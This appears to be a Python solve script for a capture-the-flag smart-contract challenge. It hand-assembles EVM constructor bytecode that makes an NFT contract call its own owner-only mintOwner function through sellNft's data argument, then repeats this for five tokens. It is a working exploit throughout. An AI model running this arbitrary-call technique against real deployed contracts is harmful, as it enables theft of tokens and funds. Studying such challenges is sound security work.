#!/usr/bin/env python3
"""
UECallNft solve script
Usage: python solve.py <rpc_url> <private_key> <challenge_address>
"""

import sys
from web3 import Web3


if len(sys.argv) != 4:
    print(__doc__)
    sys.exit(1)


RPC_URL, PRIVATE_KEY, CHALLENGE_ADDR = sys.argv[1], sys.argv[2], sys.argv[3]

w3 = Web3(Web3.HTTPProvider(RPC_URL))
assert w3.is_connected(), "Cannot connect to RPC"

account = w3.eth.account.from_key(PRIVATE_KEY)
PLAYER = account.address

print(f"[*] Connected  | chain {w3.eth.chain_id}")
print(f"[*] Player     | {PLAYER}")
print(f"[*] Balance    | {w3.from_wei(w3.eth.get_balance(PLAYER), 'ether'):.4f} ETH")


CHALLENGE_ABI = [
    {
        "name": "nftContract",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "PLAYER",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "isSolved",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "bool"}],
    },
]

NFT_ABI = [
    {
        "name": "balanceOf",
        "type": "function",
        "stateMutability": "view",
        "inputs": [{"name": "owner", "type": "address"}],
        "outputs": [{"type": "uint256"}],
    },
    {
        "name": "sellNft",
        "type": "function",
        "stateMutability": "nonpayable",
        "inputs": [
            {"name": "_id", "type": "uint256"},
            {"name": "_recipient", "type": "address"},
            {"name": "_data", "type": "bytes"},
        ],
        "outputs": [],
    },
]


def send_tx(tx):
    tx.setdefault("chainId", w3.eth.chain_id)
    tx.setdefault("gasPrice", w3.eth.gas_price)
    tx.setdefault("nonce", w3.eth.get_transaction_count(account.address))
    signed = account.sign_transaction(tx)
    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    ok = receipt.status == 1
    print(f"    tx {tx_hash.hex()[:18]}… {'✓' if ok else '✗ REVERTED'}")
    if not ok:
        raise RuntimeError(f"Transaction reverted: {tx_hash.hex()}")
    return receipt


def push(value: int) -> bytes:
    if value < 0:
        raise ValueError("push value must be non-negative")
    size = max(1, (value.bit_length() + 7) // 8)
    return bytes([0x5F + size]) + value.to_bytes(size, "big")


def op(name: str) -> bytes:
    table = {
        "MSTORE": 0x52,
        "CALL": 0xF1,
        "ISZERO": 0x15,
        "JUMPI": 0x57,
        "JUMPDEST": 0x5B,
        "STOP": 0x00,
        "REVERT": 0xFD,
        "GAS": 0x5A,
        "SHL": 0x1B,
    }
    return bytes([table[name]])


def selector(signature: str) -> bytes:
    return w3.keccak(text=signature)[:4]


def build_constructor_bytecode(nft_addr: str, player_addr: str, token_id: int) -> bytes:
    sell_selector = int.from_bytes(selector("sellNft(uint256,address,bytes)"), "big")
    mint_selector = int.from_bytes(selector("mintOwner(address)"), "big")
    nft_int = int(nft_addr, 16)
    player_int = int(player_addr, 16)

    code = bytearray()

    # calldata[0x00:0x04] = sellNft selector
    code += push(sell_selector)
    code += push(0xE0)
    code += op("SHL")
    code += push(0x00)
    code += op("MSTORE")

    # calldata[0x04:0x24] = token id
    code += push(token_id)
    code += push(0x04)
    code += op("MSTORE")

    # calldata[0x24:0x44] = _recipient = nft contract
    code += push(nft_int)
    code += push(0x24)
    code += op("MSTORE")

    # calldata[0x44:0x64] = bytes offset = 0x60
    code += push(0x60)
    code += push(0x44)
    code += op("MSTORE")

    # calldata[0x64:0x84] = nested bytes length = 0x24
    code += push(0x24)
    code += push(0x64)
    code += op("MSTORE")

    # calldata[0x84:0x88] = mintOwner selector
    code += push(mint_selector)
    code += push(0xE0)
    code += op("SHL")
    code += push(0x84)
    code += op("MSTORE")

    # calldata[0x88:0xA8] = mintOwner argument = player address
    code += push(player_int)
    code += push(0x88)
    code += op("MSTORE")

    # call nft.sellNft(tokenId, nft, abi.encodeCall(mintOwner, (player)))
    code += push(0x00)
    code += push(0x00)
    code += push(0xC4)
    code += push(0x00)
    code += push(0x00)
    code += push(nft_int)
    code += op("GAS")
    code += op("CALL")

    # revert if call failed; otherwise deploy empty runtime code
    code += op("ISZERO")
    code += push(len(code) + 4)
    code += op("JUMPI")
    code += op("STOP")
    code += op("JUMPDEST")
    code += push(0x00)
    code += push(0x00)
    code += op("REVERT")

    return bytes(code)


challenge = w3.eth.contract(
    address=w3.to_checksum_address(CHALLENGE_ADDR),
    abi=CHALLENGE_ABI,
)

nft_addr = challenge.functions.nftContract().call()
nft = w3.eth.contract(address=nft_addr, abi=NFT_ABI)

print(f"[*] Challenge  | {challenge.address}")
print(f"[*] NFT        | {nft.address}")
print(f"[*] Solved     | {challenge.functions.isSolved().call()}")
print(f"[*] NFT bal    | {nft.functions.balanceOf(PLAYER).call()}")

for token_id in range(1, 6):
    print(f"[*] Burning token {token_id} and minting replacement to player")
    initcode = build_constructor_bytecode(nft.address, PLAYER, token_id)
    send_tx(
        {
            "from": account.address,
            "data": initcode,
            "gas": 500_000,
            "value": 0,
        }
    )

final_balance = nft.functions.balanceOf(PLAYER).call()
solved = challenge.functions.isSolved().call()

print(f"[*] Final NFT balance | {final_balance}")
print(f"[*] Solved            | {solved}")

if not solved:
    raise RuntimeError("Exploit executed but challenge is not solved")

